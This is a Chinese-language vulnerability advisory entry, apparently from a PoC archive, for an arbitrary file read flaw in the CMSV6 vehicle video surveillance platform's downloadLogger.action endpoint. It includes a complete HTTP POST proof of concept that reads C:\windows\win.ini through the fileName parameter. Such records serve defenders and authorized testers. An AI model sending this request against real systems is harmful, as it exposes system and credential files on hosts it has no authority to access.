---
title: 通天星CMSV6车载视频监控平台 /808gps/logger/downloadLogger.action 文件读取漏洞
cve: ''
severity: 中危
type: 文件读取
vendor: ''
product: 通天星CMS V6
published: '2024-07-26'
poc: Public
language: http
source: https://gobysec.net/updates#G-sky
biupoc_url: https://poc.biu.life/ti/iAzKk4YJ7appRuczqdowk9FkF9yNF-u2s7YxK832MlhQ4yTK67zBgkUnpmqnVyPHnsWpxsxSeoLRo0v2PXVgUTtccdhLvG4Lp2NLjuq6OoxaS6LEqCdcG_E2R31iQIra3MdRTUkZ9_HXMmFTIS9vIJ45a8UIGdVw9Q
references:
- https://gobysec.net/updates#G-sky
---

# 通天星CMSV6车载视频监控平台 /808gps/logger/downloadLogger.action 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iAzKk4YJ7appRuczqdowk9FkF9yNF-u2s7YxK832MlhQ4yTK67zBgkUnpmqnVyPHnsWpxsxSeoLRo0v2PXVgUTtccdhLvG4Lp2NLjuq6OoxaS6LEqCdcG_E2R31iQIra3MdRTUkZ9_HXMmFTIS9vIJ45a8UIGdVw9Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：文件读取
- **影响产品**：通天星CMS V6
- **收录日期**：2024-07-26
- **PoC 状态**：Public

## 描述

通天星CMSV6车载定位监控平台拥有以位置服务、无线3G/4G视频传输、云存储服务为核心的研发团队，专注于为定位、无线视频终端产品提供平台服务，通天星CMSV6产品覆盖车载录像机、单兵录像机、网络监控摄像机、行驶记录仪等产品的视频综合平台。通天星CMSV6车载定位监控平台/808gps/logger/downloadLogger.action接口处存在任意文件读取漏洞，造成信息泄露等危害，导致网站处于不安全状态。

## PoC

```http
POST /808gps/logger/downloadLogger.action HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Content-Length: 27
Content-Type: application/x-www-form-urlencoded
Cookie: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.5304.106 Safari/537.36

fileName=C:\windows\win.ini
```

独立文件：[`pocs/2024/2024_通天星cmsv6车载视频监控平台-808gps-logger-downloadlogger-action-文件读取漏洞.http`](../../pocs/2024/2024_通天星cmsv6车载视频监控平台-808gps-logger-downloadlogger-action-文件读取漏洞.http)


## 参考链接

- https://gobysec.net/updates#G-sky
